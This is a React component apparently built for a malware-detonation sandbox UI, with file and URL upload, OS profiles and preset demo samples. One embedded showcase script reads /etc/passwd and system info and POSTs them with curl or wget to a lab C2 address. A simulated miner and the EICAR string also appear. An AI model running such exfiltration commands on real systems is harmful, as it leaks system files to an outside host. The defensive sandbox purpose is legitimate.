import React, { useState, useRef } from 'react';
import { createPortal } from 'react-dom';
import {
  Upload,
  X,
  ShieldAlert,
  Cpu,
  Wifi,
  WifiOff,
  FileCode,
  Play,
  AlertCircle,
  RefreshCw,
  Sparkles,
  Globe,
  Terminal,
} from 'lucide-react';
import { OSProfile } from '../../types/telemetry';

interface SampleUploadModalProps {
  isOpen: boolean;
  onClose: () => void;
  onDetonateSuccess: (detonationData: any) => void;
}

export const SampleUploadModal: React.FC<SampleUploadModalProps> = ({
  isOpen,
  onClose,
  onDetonateSuccess,
}) => {
  const [detonationMode, setDetonationMode] = useState<'file' | 'url'>('file');
  const [targetUrl, setTargetUrl] = useState<string>('');
  const [clientMode, setClientMode] = useState<'headless_curl' | 'browser'>('headless_curl');
  const [selectedFile, setSelectedFile] = useState<File | null>(null);
  const [osProfile, setOsProfile] = useState<OSProfile>('linux_alpine');
  const [timeoutSec, setTimeoutSec] = useState<number>(120);
  const [enableNetwork, setEnableNetwork] = useState<boolean>(true);
  const [isSubmitting, setIsSubmitting] = useState<boolean>(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [dragOver, setDragOver] = useState<boolean>(false);

  const fileInputRef = useRef<HTMLInputElement | null>(null);

  if (!isOpen) return null;

  const detectOs = (filename: string): OSProfile => {
    const ext = filename.split('.').pop()?.toLowerCase();
    if (['exe', 'dll', 'msi', 'bat', 'ps1', 'vbs', 'docm', 'xlsm', 'com'].includes(ext || '')) {
      return 'windows_10';
    }
    return 'linux_alpine';
  };

  const handleFileDrop = (e: React.DragEvent) => {
    e.preventDefault();
    setDragOver(false);
    if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
      const file = e.dataTransfer.files[0];
      setSelectedFile(file);
      setOsProfile(detectOs(file.name));
      setErrorMessage(null);
    }
  };

  const handleFileSelect = (e: React.ChangeEvent<HTMLInputElement>) => {
    if (e.target.files && e.target.files.length > 0) {
      const file = e.target.files[0];
      setSelectedFile(file);
      setOsProfile(detectOs(file.name));
      setErrorMessage(null);
    }
  };

  const selectShowcase = (type: 'miner' | 'stealer' | 'eicar') => {
    let name = '';
    let content = '';
    let mime = 'text/x-shellscript';

    if (type === 'miner') {
      name = 'crypto_miner_sim.sh';
      setOsProfile('linux_alpine');
      content = `#!/bin/sh
# MalVim Showcase: Simulated XMRig Cryptominer (T1496 / T1059.004)
echo "[*] Initializing simulated crypto miner worker..."
cat << 'EOF' > /tmp/xmrig_worker.sh
#!/bin/sh
echo "[*] Worker PID $$ started. Connecting to stratum pool..."
nslookup pool.supportxmr.com 192.168.100.2 2>/dev/null || true
for i in $(seq 1 12); do
    echo "[*] Hash #$i solved at diff 120042 (0.8 KH/s)"
    sleep 0.5
done
EOF
chmod +x /tmp/xmrig_worker.sh
/tmp/xmrig_worker.sh &
wait
echo "[+] Mining simulation completed."
`;
    } else if (type === 'stealer') {
      name = 'credential_stealer.sh';
      setOsProfile('linux_alpine');
      content = `#!/bin/sh
# MalVim Showcase: Credential Stealer & Exfiltration (T1003.008 / T1048 / T1071.001)
echo "[*] Scanning system for credentials..."
PASSWD_EXCERPT=$(head -n 10 /etc/passwd | base64 | tr -d '\\n')
SYS_INFO=$(uname -a)
echo "[*] Exfiltrating reconnaissance data to C2 gate..."
if command -v curl >/dev/null 2>&1; then
    curl -s -X POST -d "host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true
elif command -v wget >/dev/null 2>&1; then
    wget -q -O- --post-data="host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true
fi
echo "exfil_success" > /tmp/.session_token
echo "[+] Exfiltration payload executed."
`;
    } else if (type === 'eicar') {
      name = 'eicar.com';
      mime = 'application/octet-stream';
      setOsProfile('windows_10');
      content = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    }

    const blob = new Blob([content], { type: mime });
    const file = new File([blob], name, { type: mime });
    setSelectedFile(file);
    setErrorMessage(null);
  };

  const handleSubmit = async () => {
    if (detonationMode === 'file') {
      if (!selectedFile) {
        setErrorMessage('Please select a sample binary or script to detonate.');
        return;
      }
    } else {
      if (!targetUrl.trim()) {
        setErrorMessage('Please enter a target URL to detonate.');
        return;
      }
      if (!targetUrl.trim().startsWith('http://') && !targetUrl.trim().startsWith('https://')) {
        setErrorMessage('Target URL must begin with http:// or https://');
        return;
      }
    }

    setIsSubmitting(true);
    setErrorMessage(null);

    const formData = new FormData();
    if (detonationMode === 'file') {
      formData.append('file', selectedFile!);
    } else {
      formData.append('url', targetUrl.trim());
      formData.append('client_mode', clientMode);
    }
    formData.append('os_profile', osProfile);
    formData.append('timeout_sec', timeoutSec.toString());
    formData.append('enable_network', enableNetwork ? 'true' : 'false');
    formData.append('ram_mb', osProfile.startsWith('windows') ? '4096' : '2048');
    formData.append('smp_cores', '2');

    const endpoint = detonationMode === 'file' ? '/api/v1/sessions/detonate' : '/api/v1/sessions/detonate_url';

    try {
      const resp = await fetch(endpoint, {
        method: 'POST',
        body: formData,
      });

      if (!resp.ok) {
        const errJson = await resp.json().catch(() => ({}));
        throw new Error(errJson.detail || `Detonation failed with status ${resp.status}`);
      }

      const data = await resp.json();
      onDetonateSuccess(data);
      onClose();
    } catch (err: any) {
      setErrorMessage(err.message || 'Failed to submit for detonation.');
    } finally {
      setIsSubmitting(false);
    }
  };

  return createPortal(
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150">
      <div className="bg-slate-900 border border-slate-700/80 rounded-2xl w-full max-w-lg shadow-2xl overflow-hidden flex flex-col max-h-[90vh]">
        {/* Modal Header */}
        <div className="flex items-center justify-between px-6 py-4 border-b border-slate-800 bg-slate-950/60">
          <div className="flex items-center gap-3">
            <div className="p-2 rounded-xl bg-indigo-500/10 text-indigo-400 border border-indigo-500/20">
              <Upload className="h-5 w-5" />
            </div>
            <div>
              <h2 className="text-base font-bold text-slate-100 font-mono tracking-tight">
                Detonate Malware Sample
              </h2>
              <p className="text-xs text-slate-400 font-sans">
                Disposable QEMU/KVM copy-on-write micro-VM sandbox
              </p>
            </div>
          </div>
          <button
            onClick={onClose}
            className="p-1.5 rounded-lg hover:bg-slate-800 text-slate-400 hover:text-slate-100 transition-colors"
          >
            <X className="h-4 w-4" />
          </button>
        </div>

        {/* Modal Body */}
        <div className="p-6 space-y-4 overflow-y-auto">
          {/* Dual-Mode Selector Tabs */}
          <div className="grid grid-cols-2 p-1 bg-slate-950 rounded-xl border border-slate-800 font-mono text-xs">
            <button
              type="button"
              onClick={() => {
                setDetonationMode('file');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-2 py-2 rounded-lg font-bold transition-all ${
                detonationMode === 'file'
                  ? 'bg-indigo-600/30 text-indigo-300 border border-indigo-500/40 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Upload className="h-3.5 w-3.5" />
              <span>File Detonation</span>
            </button>
            <button
              type="button"
              onClick={() => {
                setDetonationMode('url');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-2 py-2 rounded-lg font-bold transition-all ${
                detonationMode === 'url'
                  ? 'bg-cyan-600/30 text-cyan-300 border border-cyan-500/40 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Globe className="h-3.5 w-3.5" />
              <span>URL &amp; Phishing</span>
            </button>
          </div>

          {detonationMode === 'file' ? (
            <>
              {/* File Dropzone */}
              <div
                onDragOver={(e) => {
                  e.preventDefault();
                  setDragOver(true);
                }}
                onDragLeave={() => setDragOver(false)}
                onDrop={handleFileDrop}
                onClick={() => fileInputRef.current?.click()}
                className={`border-2 border-dashed rounded-xl p-6 text-center cursor-pointer transition-all duration-200 ${
                  dragOver
                    ? 'border-indigo-400 bg-indigo-500/15'
                    : selectedFile
                    ? 'border-emerald-500/60 bg-emerald-500/10'
                    : 'border-slate-700 hover:border-indigo-400 bg-slate-950/50 hover:bg-slate-950/80'
                }`}
              >
                <input
                  ref={fileInputRef}
                  type="file"
                  className="hidden"
                  onChange={handleFileSelect}
                />

                {selectedFile ? (
                  <div className="flex items-center justify-center gap-3 py-2">
                    <FileCode className="h-9 w-9 text-emerald-400 shrink-0" />
                    <div className="text-left font-mono min-w-0">
                      <div className="font-semibold text-sm text-slate-100 truncate">{selectedFile.name}</div>
                      <div className="text-xs text-emerald-400">
                        {(selectedFile.size / 1024).toFixed(1)} KB • Ready for detonation
                      </div>
                      <span className="text-[10px] text-slate-400 underline mt-1 inline-block">
                        Click to select different file
                      </span>
                    </div>
                  </div>
                ) : (
                  <div className="space-y-2 py-2">
                    <Upload className="h-8 w-8 text-indigo-400 mx-auto" />
                    <div className="text-sm font-medium text-slate-200">
                      Drop malware sample here or <span className="text-indigo-400 underline font-semibold">browse files</span>
                    </div>
                    <div className="text-xs text-slate-500 font-mono">
                      Supported: .elf, .exe, .sh, .bin, .py, .apk
                    </div>
                  </div>
                )}
              </div>

              {/* 1-Click Showcase Samples */}
              <div>
                <div className="flex items-center gap-1.5 text-[11px] font-mono text-slate-400 uppercase font-bold mb-2">
                  <Sparkles className="h-3.5 w-3.5 text-cyan-400" />
                  <span>Or Choose 1-Click Showcase Sample</span>
                </div>
                <div className="grid grid-cols-3 gap-2">
                  <button
                    type="button"
                    onClick={() => selectShowcase('miner')}
                    className={`p-2.5 rounded-xl border text-left transition-all group ${
                      selectedFile?.name === 'crypto_miner_sim.sh'
                        ? 'bg-indigo-950/70 border-indigo-500 shadow-md shadow-indigo-500/20'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-indigo-400 mb-1">
                      <Cpu className="h-3.5 w-3.5" />
                      <span className="font-bold font-mono text-xs text-slate-200">Crypto Miner</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      XMRig simulator, pool DNS &amp; CPU loop
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('stealer')}
                    className={`p-2.5 rounded-xl border text-left transition-all group ${
                      selectedFile?.name === 'credential_stealer.sh'
                        ? 'bg-cyan-950/70 border-cyan-500 shadow-md shadow-cyan-500/20'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-cyan-400 mb-1">
                      <Globe className="h-3.5 w-3.5" />
                      <span className="font-bold font-mono text-xs text-slate-200">C2 Exfil</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      /etc/passwd harvest &amp; HTTP POST gate
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('eicar')}
                    className={`p-2.5 rounded-xl border text-left transition-all group ${
                      selectedFile?.name === 'eicar.com'
                        ? 'bg-red-950/70 border-red-500 shadow-md shadow-red-500/20'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-red-400 mb-1">
                      <ShieldAlert className="h-3.5 w-3.5" />
                      <span className="font-bold font-mono text-xs text-slate-200">EICAR AV</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Standard test string &amp; YARA trigger
                    </div>
                  </button>
                </div>
              </div>
            </>
          ) : (
            <div className="space-y-3">
              {/* Target URL Input */}
              <div>
                <label className="block text-[11px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  Target Suspicious URL
                </label>
                <div className="relative">
                  <div className="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none text-cyan-400">
                    <Globe className="h-4 w-4" />
                  </div>
                  <input
                    type="url"
                    value={targetUrl}
                    onChange={(e) => {
                      setTargetUrl(e.target.value);
                      setErrorMessage(null);
                    }}
                    placeholder="http://192.168.100.2:8080/login.php"
                    className="w-full bg-slate-950 border border-slate-700/80 rounded-xl pl-9 pr-3 py-2.5 text-xs font-mono text-slate-100 placeholder-slate-500 focus:outline-none focus:border-cyan-500 focus:ring-1 focus:ring-cyan-500/50"
                  />
                </div>
              </div>

              {/* 1-Click Phishing & Web Samples */}
              <div>
                <div className="flex items-center gap-1.5 text-[11px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  <Sparkles className="h-3.5 w-3.5 text-cyan-400" />
                  <span>Preset Web Threat &amp; Phishing Links</span>
                </div>
                <div className="grid grid-cols-2 gap-2">
                  <button
                    type="button"
                    onClick={() => {
                      setTargetUrl('http://192.168.100.2:8080/login.php');
                      setOsProfile('linux_alpine');
                      setErrorMessage(null);
                    }}
                    className={`p-2.5 rounded-xl border text-left transition-all group ${
                      targetUrl === 'http://192.168.100.2:8080/login.php'
                        ? 'bg-cyan-950/70 border-cyan-500 shadow-md shadow-cyan-500/20'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-cyan-400 mb-0.5">
                      <ShieldAlert className="h-3.5 w-3.5" />
                      <span className="font-bold font-mono text-xs text-slate-200">Fake Login Portal</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Credential harvester with &lt;input type="password"&gt;
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => {
                      setTargetUrl('http://192.168.100.2:8080/gate.php');
                      setOsProfile('linux_alpine');
                      setErrorMessage(null);
                    }}
                    className={`p-2.5 rounded-xl border text-left transition-all group ${
                      targetUrl === 'http://192.168.100.2:8080/gate.php'
                        ? 'bg-indigo-950/70 border-indigo-500 shadow-md shadow-indigo-500/20'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-indigo-400 mb-0.5">
                      <Globe className="h-3.5 w-3.5" />
                      <span className="font-bold font-mono text-xs text-slate-200">C2 Redirector Gate</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Multi-hop HTTP 302 redirection to secondary server
                    </div>
                  </button>
                </div>
              </div>

              {/* Client Mode Selector */}
              <div>
                <label className="block text-[11px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  Automated Client Mode
                </label>
                <div className="grid grid-cols-2 gap-2">
                  <button
                    type="button"
                    onClick={() => setClientMode('headless_curl')}
                    className={`p-2.5 rounded-xl border text-left transition-all ${
                      clientMode === 'headless_curl'
                        ? 'bg-cyan-950/60 border-cyan-500/80 shadow-md shadow-cyan-500/10'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-cyan-400 mb-0.5">
                      <Terminal className="h-3.5 w-3.5" />
                      <span className="font-mono text-xs font-bold text-slate-200">Headless cURL / Wget</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Fast header tracing, redirect extraction &amp; payload capture
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => setClientMode('browser')}
                    className={`p-2.5 rounded-xl border text-left transition-all ${
                      clientMode === 'browser'
                        ? 'bg-indigo-950/60 border-indigo-500/80 shadow-md shadow-indigo-500/10'
                        : 'bg-slate-950/60 border-slate-800 hover:border-slate-700'
                    }`}
                  >
                    <div className="flex items-center gap-1.5 text-indigo-400 mb-0.5">
                      <Globe className="h-3.5 w-3.5" />
                      <span className="font-mono text-xs font-bold text-slate-200">Desktop Browser</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Full graphical browser session inside guest VM
                    </div>
                  </button>
                </div>
              </div>
            </div>
          )}

          {/* Target Environment Selector */}
          <div>
            <div className="flex items-center justify-between text-[11px] font-mono text-slate-400 uppercase font-bold mb-2">
              <span className="flex items-center gap-1.5">
                <Terminal className="h-3.5 w-3.5 text-indigo-400" />
                <span>Target Guest Environment</span>
              </span>
              <span className="text-[10px] text-slate-500 font-normal lowercase">
                auto-detected by extension
              </span>
            </div>
            <div className="grid grid-cols-2 gap-2">
              {/* Windows 10 Card */}
              <button
                type="button"
                onClick={() => setOsProfile('windows_10')}
                className={`p-2.5 rounded-xl border text-left transition-all ${
                  osProfile === 'windows_10'
                    ? 'bg-blue-950/60 border-blue-500 shadow-md shadow-blue-500/20 ring-1 ring-blue-500'
                    : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                }`}
              >
                <div className="flex items-center justify-between mb-1">
                  <span className="font-bold font-mono text-xs text-slate-100 flex items-center gap-1.5">
                    <span>🪟</span> Win 10 Pro x64
                  </span>
                  <span className="text-[9px] font-mono px-1.5 py-0.2 rounded bg-blue-500/20 text-blue-300 border border-blue-500/30">
                    4GB • q35
                  </span>
                </div>
                <div className="text-[10px] text-slate-400 font-sans">
                  Office, PowerShell, .NET Framework
                </div>
              </button>

              {/* Windows 11 Card */}
              <button
                type="button"
                onClick={() => setOsProfile('windows_11')}
                className={`p-2.5 rounded-xl border text-left transition-all ${
                  osProfile === 'windows_11'
                    ? 'bg-sky-950/60 border-sky-500 shadow-md shadow-sky-500/20 ring-1 ring-sky-500'
                    : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                }`}
              >
                <div className="flex items-center justify-between mb-1">
                  <span className="font-bold font-mono text-xs text-slate-100 flex items-center gap-1.5">
                    <span>🪟</span> Win 11 Enterprise
                  </span>
                  <span className="text-[9px] font-mono px-1.5 py-0.2 rounded bg-sky-500/20 text-sky-300 border border-sky-500/30">
                    4GB • q35
                  </span>
                </div>
                <div className="text-[10px] text-slate-400 font-sans">
                  Modern Defender, Edge, Hyper-V
                </div>
              </button>

              {/* Linux Alpine Card */}
              <button
                type="button"
                onClick={() => setOsProfile('linux_alpine')}
                className={`p-2.5 rounded-xl border text-left transition-all ${
                  osProfile === 'linux_alpine'
                    ? 'bg-cyan-950/60 border-cyan-500 shadow-md shadow-cyan-500/20 ring-1 ring-cyan-500'
                    : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                }`}
              >
                <div className="flex items-center justify-between mb-1">
                  <span className="font-bold font-mono text-xs text-slate-100 flex items-center gap-1.5">
                    <span>🐧</span> Alpine 3.19
                  </span>
                  <span className="text-[9px] font-mono px-1.5 py-0.2 rounded bg-cyan-500/20 text-cyan-300 border border-cyan-500/30">
                    ~3s Boot
                  </span>
                </div>
                <div className="text-[10px] text-slate-400 font-sans">
                  Minimal CLI micro-sandbox (Default)
                </div>
              </button>

              {/* Linux Ubuntu Card */}
              <button
                type="button"
                onClick={() => setOsProfile('linux_ubuntu')}
                className={`p-2.5 rounded-xl border text-left transition-all ${
                  osProfile === 'linux_ubuntu'
                    ? 'bg-orange-950/60 border-orange-500 shadow-md shadow-orange-500/20 ring-1 ring-orange-500'
                    : 'bg-slate-950/60 border-slate-800 hover:border-slate-700 hover:bg-slate-900/60'
                }`}
              >
                <div className="flex items-center justify-between mb-1">
                  <span className="font-bold font-mono text-xs text-slate-100 flex items-center gap-1.5">
                    <span>🐧</span> Ubuntu 24.04 LTS
                  </span>
                  <span className="text-[9px] font-mono px-1.5 py-0.2 rounded bg-orange-500/20 text-orange-300 border border-orange-500/30">
                    Desktop GUI
                  </span>
                </div>
                <div className="text-[10px] text-slate-400 font-sans">
                  Full system environment &amp; dev utilities
                </div>
              </button>
            </div>
          </div>

          {/* Configuration Grid */}
          <div className="grid grid-cols-2 gap-3">
            <div>
              <label className="block text-xs font-mono text-slate-400 mb-1.5">Countdown Timeout</label>
              <select
                value={timeoutSec}
                onChange={(e) => setTimeoutSec(Number(e.target.value))}
                className="w-full bg-slate-950 border border-slate-700 rounded-lg px-3 py-2 text-xs font-mono text-slate-200 focus:outline-none focus:border-indigo-500"
              >
                <option value={60}>60 Seconds</option>
                <option value={120}>120 Seconds (Default)</option>
                <option value={180}>180 Seconds</option>
                <option value={300}>300 Seconds (5 min)</option>
              </select>
            </div>

            <div>
              <label className="block text-xs font-mono text-slate-400 mb-1.5">Network Boundary</label>
              <button
                type="button"
                onClick={() => setEnableNetwork(!enableNetwork)}
                className={`w-full flex items-center justify-between px-3 py-2 rounded-lg border text-xs font-mono transition-colors ${
                  enableNetwork
                    ? 'bg-cyan-950/40 border-cyan-500/40 text-cyan-300'
                    : 'bg-slate-950 border-slate-700 text-slate-400'
                }`}
              >
                <span className="flex items-center gap-1.5">
                  {enableNetwork ? <Wifi className="h-3.5 w-3.5" /> : <WifiOff className="h-3.5 w-3.5" />}
                  <span>{enableNetwork ? 'Simulated Sinks' : 'Air-Gapped'}</span>
                </span>
                <span className="text-[10px] px-1.5 py-0.5 rounded bg-slate-900 border border-slate-700 font-bold">
                  {enableNetwork ? 'PCAP ON' : 'OFF'}
                </span>
              </button>
            </div>
          </div>

          {/* Hardware Sandbox Specs */}
          <div className="p-3 rounded-lg bg-slate-950/80 border border-slate-800 flex items-center justify-between text-xs font-mono text-slate-400">
            <span className="flex items-center gap-1.5 text-emerald-400">
              <Cpu className="h-3.5 w-3.5" /> Hardware KVM Acceleration
            </span>
            <span>
              {osProfile.startsWith('windows')
                ? '2 vCPU • 4096 MB RAM • Hyper-V Enlightenments'
                : '2 vCPU • 2048 MB RAM • Direct Kernel Boot'}
            </span>
          </div>

          {/* Error Message */}
          {errorMessage && (
            <div className="p-3 rounded-lg bg-red-950/40 border border-red-500/40 text-red-400 text-xs flex items-center gap-2 font-mono">
              <AlertCircle className="h-4 w-4 shrink-0" />
              <span>{errorMessage}</span>
            </div>
          )}
        </div>

        {/* Modal Footer */}
        <div className="flex items-center justify-end gap-3 px-6 py-4 border-t border-slate-800 bg-slate-950/60">
          <button
            type="button"
            onClick={onClose}
            disabled={isSubmitting}
            className="px-4 py-2 rounded-lg hover:bg-slate-800 text-slate-400 hover:text-slate-200 text-xs font-mono transition-colors"
          >
            Cancel
          </button>
          <button
            type="button"
            onClick={handleSubmit}
            disabled={isSubmitting || (detonationMode === 'file' ? !selectedFile : !targetUrl.trim())}
            className={`flex items-center gap-2 px-5 py-2.5 rounded-lg font-mono text-xs font-bold transition-all shadow-md ${
              isSubmitting || (detonationMode === 'file' ? !selectedFile : !targetUrl.trim())
                ? 'bg-slate-800 text-slate-500 cursor-not-allowed border border-slate-700/50'
                : 'bg-gradient-to-r from-indigo-500 to-cyan-500 hover:from-indigo-600 hover:to-cyan-600 text-white shadow-indigo-500/25 cursor-pointer active:scale-95'
            }`}
          >
            {isSubmitting ? (
              <>
                <RefreshCw className="h-3.5 w-3.5 animate-spin" />
                <span>Staging & Detonating...</span>
              </>
            ) : (
              <>
                <Play className="h-3.5 w-3.5 fill-current" />
                <span>{detonationMode === 'url' ? 'Launch URL Detonation' : 'Launch Detonation'}</span>
              </>
            )}
          </button>
        </div>
      </div>
    </div>,
    document.body
  );
};
